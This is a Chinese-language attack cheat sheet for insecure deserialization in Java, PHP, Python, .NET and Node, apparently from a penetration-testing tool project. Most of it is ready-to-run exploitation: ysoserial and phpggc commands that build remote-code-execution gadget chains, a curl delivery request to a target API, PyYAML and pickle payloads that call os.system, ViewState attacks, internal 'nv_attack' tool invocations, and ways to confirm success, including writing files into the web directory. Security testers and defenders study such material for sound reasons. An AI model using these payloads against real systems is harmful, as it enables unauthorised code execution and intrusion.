# 反序列化（Java / PHP / Python / .NET / Node）

## 1. 入口识别
- 参数/头/饼干中携带 base64、hex、`rO0AB`、`H4sI`、`O:`、`a:`、`s:`、`gASV`、`\x80\x04`。
- 功能：记住我 Cookie（Java Shiro、PHP Laravel）、导入配置、会话存储（Redis）、RPC（Hessian/ Dubbo）、消息队列。
- 报错指纹：`InvalidClassException`、`ObjectInputStream`、`unserialize()`、`__PHP_Incomplete_Class`、`pickle.UnpicklingError`、`BinaryFormatter`、`ysoserial`。

## 2. Java
- 魔术方法/利用链：CommonsCollections1-7、CommonsBeanutils1、Groovy1、Spring1/2、Hibernate、ROME、C3P0、Jdk7u21、URLDNS（检测）。
- 生成命令：
  `java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w0`
  `java -jar ysoserial.jar URLDNS 'http://OOB/' | base64 -w0`（无利用链也可验证）
- 投递：`curl -s http://target/api -H 'Content-Type: application/json' --data "{\"data\":\"<base64>\"}"`
- 本项目：`nv_attack tool=deserchain args=["http://target/api","--gadget","CommonsCollections1","--jar","ysoserial.jar","--cmd","id"]`
- 检测：`nv_attack tool=deser args=["http://target/api","--param","data","--json"]`

## 3. PHP
- `unserialize()` 常见入口：Cookie、`?data=`、缓存文件。
- 链生成：`phpggc Laravel/RCE1 system id | base64 -w0`
- 利用链类：Laravel/Symfony/Guzzle/Monolog/ThinkPHP/WordPress。
- 字符串逃逸（过滤后长度变化）：`O:8:"stdClass"...` 与 `S:...`；用小 payload 逐步验证。
- phar 反序列化：上传 PHAR 文件（`phar://` 触发 `__destruct`），可绕过文件类型检测。

## 4. Python pickle / PyYAML
- pickle 检测：base64 `gASV...`；生成：`python -c "import pickle,os,base64;class R:...;"`（自定义 `__reduce__` 执行 os.system）。
- PyYAML：`!!python/object/apply:os.system ["id"]`。

## 5. .NET
- BinaryFormatter / TypeNameHandling（Json.NET）：`ObjectDataProvider` + `ExpandedWrapper`；`ysoserial.net -g ObjectDataProvider -f Json.Net -c id`。
- ViewState：`__VIEWSTATE` 无 MAC 校验 → `ysoserial.net -p ViewState`。

## 6. 验证与利用
- 无回显：OOB（URLDNS / DNSLog）先确认反序列化触发；
- 有回显：`sleep 5` / `id` 输出 / 写文件到 web 目录；
- 判据：延迟 ≥ 4s 或响应出现命令输出 / OOB 命中。
